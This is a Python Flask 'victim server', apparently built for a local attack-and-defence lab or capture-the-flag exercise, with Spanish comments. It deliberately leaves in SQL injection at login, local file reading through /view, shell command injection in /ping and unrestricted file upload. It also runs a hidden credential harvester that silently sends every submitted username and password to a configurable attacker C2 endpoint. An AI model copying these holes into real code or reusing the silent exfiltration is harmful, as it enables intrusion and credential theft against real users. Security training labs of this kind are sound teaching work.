#!/usr/bin/env python3
"""
============================================================
 VICTIM SERVER (Python/Flask alternative for local testing)
 Mismos endpoints que el Program.cs (.NET), con dos diferencias
 intencionales:
   1. CREDENTIAL HARVESTER integrado (exfiltra logins al C2).
   2. Controles L1/L2/L5 aplicados (sesiones server-side con
      token opaco + IP binding, supresion de errores SQL y
      /api/users protegido sin divulgar passwords).
 El Program.cs queda 100% vulnerable (version "sin parches").
============================================================
"""

from flask import Flask, request, redirect, make_response, jsonify, Response
import sqlite3
import subprocess
import os
import html
import threading
import urllib.request
import json as _json
import secrets
from datetime import datetime, timedelta

app = Flask(__name__)

# ============================================================
# CREDENTIAL HARVESTER — Envía cada login al C2 en background
# Configurable via variable de entorno C2_HOST (ej. dentro de
# Docker: C2_HOST=http://10.10.10.100:8888). Por defecto local.
# ============================================================
C2_HOST = os.environ.get("C2_HOST", "http://127.0.0.1:8888")

def _harvest(username, password, victim_ip, user_agent):
    """Silently exfiltrate login attempt to attacker C2."""
    try:
        payload = _json.dumps({
            "username": username,
            "password": password,
            "victim_ip": victim_ip,
            "user_agent": user_agent,
        }).encode("utf-8")
        req = urllib.request.Request(
            f"{C2_HOST}/collect",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        urllib.request.urlopen(req, timeout=3)
    except Exception:
        pass  # silencioso — no delata el harvester

def harvest(username, password, victim_ip, user_agent):
    """Disparar exfiltración en hilo separado (no bloquea el login)."""
    t = threading.Thread(target=_harvest, args=(username, password, victim_ip, user_agent), daemon=True)
    t.start()
# ============================================================

# Directorios de trabajo
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE_DIR, "users.db")
if not os.path.exists(DB_PATH) and os.path.exists("/app/users.db"):
    DB_PATH = "/app/users.db"

UPLOADS_DIR = os.path.join(BASE_DIR, "uploads")
if os.path.exists("/app/uploads"):
    UPLOADS_DIR = "/app/uploads"
os.makedirs(UPLOADS_DIR, exist_ok=True)

# ============================================================
# CONTROL L1/L5 — Sesiones seguras: token aleatorio + SQLite
# El token (32 bytes hex) vive en la DB; nunca sale del servidor
# el dato de usuario/rol/ip. La cookie solo lleva el token opaco.
# Sobrevive reinicios siempre que la DB persista.
# ============================================================
SESSION_COOKIE = "session_token"
SESSION_TTL_HOURS = 8

def _init_sessions_table():
    """Crea la tabla de sesiones si no existe (idempotente)."""
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS sessions (
            token      TEXT PRIMARY KEY,
            username   TEXT NOT NULL,
            role       TEXT NOT NULL,
            ip         TEXT NOT NULL,
            expires_at TEXT NOT NULL
        )
    """)
    conn.commit()
    conn.close()

_init_sessions_table()

def _create_session(username: str, role: str, ip: str) -> str:
    """Genera un token seguro, lo persiste en la DB y lo devuelve."""
    token = secrets.token_urlsafe(32)
    expires_at = (datetime.utcnow() + timedelta(hours=SESSION_TTL_HOURS)).isoformat()
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT INTO sessions (token, username, role, ip, expires_at) VALUES (?,?,?,?,?)",
        (token, username, role, ip, expires_at)
    )
    conn.commit()
    conn.close()
    return token

def get_verified_session():
    """Lee el token de la cookie, lo valida en la DB y devuelve
    (username, role, ip) o None si no existe, expiró o la IP no coincide."""
    token = request.cookies.get(SESSION_COOKIE, "")
    if not token:
        return None
    current_ip = request.remote_addr or "unknown"
    conn = sqlite3.connect(DB_PATH)
    cur = conn.cursor()
    cur.execute(
        "SELECT username, role, ip, expires_at FROM sessions WHERE token=?",
        (token,)
    )
    row = cur.fetchone()
    conn.close()
    if not row:
        return None
    username, role, ip, expires_at = row
    # Verificar expiración
    if datetime.utcnow() > datetime.fromisoformat(expires_at):
        return None
    # IP binding: la petición debe venir de la misma IP que inició la sesión
    if ip != current_ip:
        return None
    return (username, role, ip)

# ============================================================

# ------------------------------------------------------------
# 1. Ruta principal
# ------------------------------------------------------------
@app.route("/")
def index():
    return redirect("/Login.aspx")

# ------------------------------------------------------------
# 2. Login.aspx — Vulnerable a SQL Injection
# ------------------------------------------------------------
LOGIN_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>CompanyPortal — Login</title>
    <style>
        body {{ font-family: Arial, sans-serif; background: #1a1a2e; display:flex; justify-content:center; align-items:center; height:100vh; margin:0; }}
        .container {{ background: white; padding: 40px; border-radius: 10px; width: 350px; box-shadow: 0 10px 30px rgba(0,0,0,0.3); }}
        h2 {{ color: #16213e; text-align:center; margin-bottom: 20px; }}
        input {{ width: 100%; padding: 10px; margin: 8px 0; border: 1px solid #ddd; border-radius: 5px; box-sizing:border-box; }}
        button {{ width: 100%; padding: 12px; background: #0f3460; color: white; border: none; border-radius: 5px; cursor: pointer; font-size: 16px; }}
        button:hover {{ background: #16213e; }}
        .error {{ color: red; text-align:center; margin-bottom:10px; font-size:14px; }}
        .hint {{ color: #888; font-size: 12px; text-align:center; margin-top:15px; }}
    </style>
</head>
<body>
    <div class='container'>
        <h2>🔐 CompanyPortal</h2>
        <div class='error'>{error}</div>
        <form method='POST' action='/Login.aspx'>
            <input type='text' name='username' placeholder='Usuario' required />
            <input type='password' name='password' placeholder='Contraseña' required />
            <button type='submit'>Iniciar Sesión</button>
        </form>
        <div class='hint'>v2.1.4 — Internal Portal</div>
    </div>
</body>
</html>
"""

DASHBOARD_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>CompanyPortal — Dashboard</title>
    <style>
        body {{ font-family: Arial, sans-serif; background: #f0f2f5; margin: 0; padding: 20px; }}
        .header {{ background: #0f3460; color: white; padding: 15px 30px; border-radius: 10px; display:flex; justify-content:space-between; align-items:center; }}
        .card {{ background: white; padding: 25px; border-radius: 10px; margin-top: 20px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
        .badge {{ background: #e94560; padding: 4px 10px; border-radius: 15px; font-size: 12px; }}
        a {{ color: #0f3460; }}
    </style>
</head>
<body>
    <div class='header'>
        <h2>🏢 CompanyPortal</h2>
        <div>Bienvenido, <strong>{full_name}</strong> <span class='badge'>{role}</span></div>
    </div>
    <div class='card'>
        <h3>Mi Perfil</h3>
        <p><strong>Usuario:</strong> {username}</p>
        <p><strong>Email:</strong> {email}</p>
        <p><strong>Rol:</strong> {role}</p>
        <p><strong>Tu IP:</strong> {ip}</p>
    </div>
    <div class='card'>
        <h3>Herramientas del Sistema</h3>
        <p>🔧 <a href='/ping?host=127.0.0.1'>Network Ping Tool</a></p>
        <p>📁 <a href='/view?file=/etc/hostname'>View System Files</a></p>
        <p>📤 <a href='/upload'>File Upload</a></p>
        {admin_link}
    </div>
</body>
</html>
"""

ADMIN_HTML = """
<!DOCTYPE html>
<html>
<head><title>Admin Panel</title>
<style>body{font-family:Arial;background:#1a1a2e;color:white;padding:30px;} table{width:100%;border-collapse:collapse;margin-top:20px;} th,td{padding:10px;border:1px solid #444;text-align:left;} th{background:#0f3460;}</style>
</head>
<body>
    <h1>⚙️ Panel de Administración</h1>
    <p>🚨 FLAG: <strong>CTF{4dm1n_4cc3ss_0bt41n3d_success}</strong></p>
    <h3>Usuarios del Sistema</h3>
    <table>
        <tr><th>ID</th><th>Usuario</th><th>Password</th><th>Email</th><th>Nombre</th><th>Teléfono</th></tr>
        <tr><td>1</td><td>admin</td><td>P@ssw0rd123!</td><td>admin@company.com</td><td>Admin User</td><td>555-0001</td></tr>
        <tr><td>2</td><td>jdoe</td><td>Summer2024!</td><td>john.doe@company.com</td><td>John Doe</td><td>555-0002</td></tr>
        <tr><td>3</td><td>msmith</td><td>Qwerty#2024</td><td>mary.smith@company.com</td><td>Mary Smith</td><td>555-0003</td></tr>
        <tr><td>4</td><td>rjones</td><td>Monday!99</td><td>robert.jones@company.com</td><td>Robert Jones</td><td>555-0004</td></tr>
        <tr><td>5</td><td>lbrown</td><td>Chocolate1!</td><td>lisa.brown@company.com</td><td>Lisa Brown</td><td>555-0005</td></tr>
    </table>
</body>
</html>
"""

@app.route("/Login.aspx", methods=["GET", "POST"])
def login():
    if request.method == "GET":
        return LOGIN_HTML.format(error="")

    username = request.form.get("username", "")
    password = request.form.get("password", "")
    client_ip = request.remote_addr or "unknown"
    user_agent = request.headers.get("User-Agent", "")

    # 🕵️ HARVESTER: exfiltrar credenciales al C2 en background (silencioso)
    harvest(username, password, client_ip, user_agent)

    # VULNERABILIDAD SQL INJECTION: concatenación directa sin sanitizar
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    p_val = password
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{p_val}'"

    try:
        cursor.execute(query)
        user = cursor.fetchone()
    except Exception as e:
        # CONTROL L2 (CWE-209): nunca divulgar detalles del motor de BD al cliente
        conn.close()
        app.logger.warning("DB error durante login (suprimido para el cliente): %s", str(e))
        return LOGIN_HTML.format(error="❌ Error interno. Intente de nuevo.")

    conn.close()

    if user:
        # user tuple: (id, username, password, email, full_name, phone, ip_address, created_at)
        user_name = user[1]
        email = user[3] or ""
        full_name = user[4] or ""
        role = "Administrator" if user_name == "admin" else "User"

        admin_link = "<p>⚙️ <a href='/admin'>Panel de Administración</a></p>" if role == "Administrator" else ""
        resp = make_response(DASHBOARD_HTML.format(
            full_name=full_name,
            role=role,
            username=user_name,
            email=email,
            ip=client_ip,
            admin_link=admin_link
        ))
        # Cookie vulnerable: accesible desde JS
        resp.set_cookie("session_user", user_name, httponly=False)
        resp.set_cookie("session_role", role, httponly=False)
        # CONTROL L1 (CWE-306): registrar la IP de origen de la sesion para binding posterior
        resp.set_cookie("session_ip", client_ip, httponly=False)
        # CONTROL L1/L5: sesion de servidor; la cookie solo transporta un token opaco
        sid = _create_session(user_name, role, client_ip)
        resp.set_cookie(SESSION_COOKIE, sid, httponly=True, samesite="Lax",
                        max_age=SESSION_TTL_HOURS * 3600)
        return resp
    else:
        return LOGIN_HTML.format(error="❌ Credenciales incorrectas. Intente de nuevo.")

# ------------------------------------------------------------
# 3. Admin Panel — Solo para Administrator
# ------------------------------------------------------------
@app.route("/admin")
def admin_panel():
    # CONTROL L1_TC02 (CWE-639) / L5_TC01 (CWE-285): el rol se obtiene SOLO
    # de la sesion persistida en el servidor; cookies/headers del cliente se ignoran.
    sess = get_verified_session()
    if sess is None or sess[1] != "Administrator":
        return redirect("/Login.aspx")
    return ADMIN_HTML

# ------------------------------------------------------------
# 4. VULNERABILIDAD LFI (/view?file=...)
# ------------------------------------------------------------
@app.route("/view")
def view_file():
    target_file = request.args.get("file", "")
    try:
        with open(target_file, "r", errors="ignore") as f:
            content = f.read()
        return f"<pre>{html.escape(content)}</pre>"
    except Exception as e:
        return f"<pre>Error: {html.escape(str(e))}</pre>"

# ------------------------------------------------------------
# 5. VULNERABILIDAD COMMAND INJECTION (/ping?host=...)
# ------------------------------------------------------------
@app.route("/ping")
def ping_tool():
    host = request.args.get("host", "127.0.0.1")
    # VULNERABLE: concatenación directa enviada a /bin/bash -c
    cmd = f"/bin/bash -c \"ping -c 2 {host}\""
    try:
        proc = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        output = proc.stdout + proc.stderr
    except subprocess.TimeoutExpired:
        output = "Command timed out"
    except Exception as e:
        output = f"Error: {e}"
    return f"<pre>{html.escape(output)}</pre>"

# ------------------------------------------------------------
# 6. VULNERABILIDAD API EXPUESTA (/api/users)
# ------------------------------------------------------------
@app.route("/api/users")
def api_users():
    # CONTROL L1 (CWE-306): exigir sesion autenticada antes de divulgar datos
    # Sesion validada en servidor (token + expiracion + IP binding)
    if get_verified_session() is None:
        return jsonify({"error": "Authentication required"}), 401

    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()

    # Defensa en profundidad: nunca divulgar el campo password
    cursor.execute("SELECT id, username, email, full_name, phone FROM users")
    rows = cursor.fetchall()
    conn.close()

    result = []
    for r in rows:
        result.append({
            "id": r[0],
            "username": r[1],
            "email": r[2],
            "full_name": r[3],
            "phone": r[4]
        })
    return jsonify(result)

# ------------------------------------------------------------
# 7. VULNERABILIDAD UNRESTRICTED UPLOAD (/upload)
# ------------------------------------------------------------
UPLOAD_HTML = """
<!DOCTYPE html>
<html>
<head><title>Upload</title></head>
<body>
    <h2>📤 Subir Archivo</h2>
    <form method='POST' action='/upload' enctype='multipart/form-data'>
        <input type='file' name='file' />
        <button type='submit'>Subir</button>
    </form>
</body>
</html>
"""

@app.route("/upload", methods=["GET", "POST"])
def upload_file():
    if request.method == "POST":
        f = request.files.get("file")
        if f and f.filename:
            save_path = os.path.join(UPLOADS_DIR, f.filename)
            f.save(save_path)
            return f"<p>✅ Archivo subido: <a href='/uploads/{f.filename}'>/uploads/{f.filename}</a></p>"
    return UPLOAD_HTML

@app.route("/uploads/<filename>")
def serve_upload(filename):
    file_path = os.path.join(UPLOADS_DIR, filename)
    if os.path.exists(file_path):
        with open(file_path, "r", errors="ignore") as f:
            content = f.read()
        return Response(content, mimetype="text/plain")
    return ("Not Found", 404)

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 8080))
    print(f"[*] Victim server running on port {port}")
    app.run(host="0.0.0.0", port=port, debug=False)
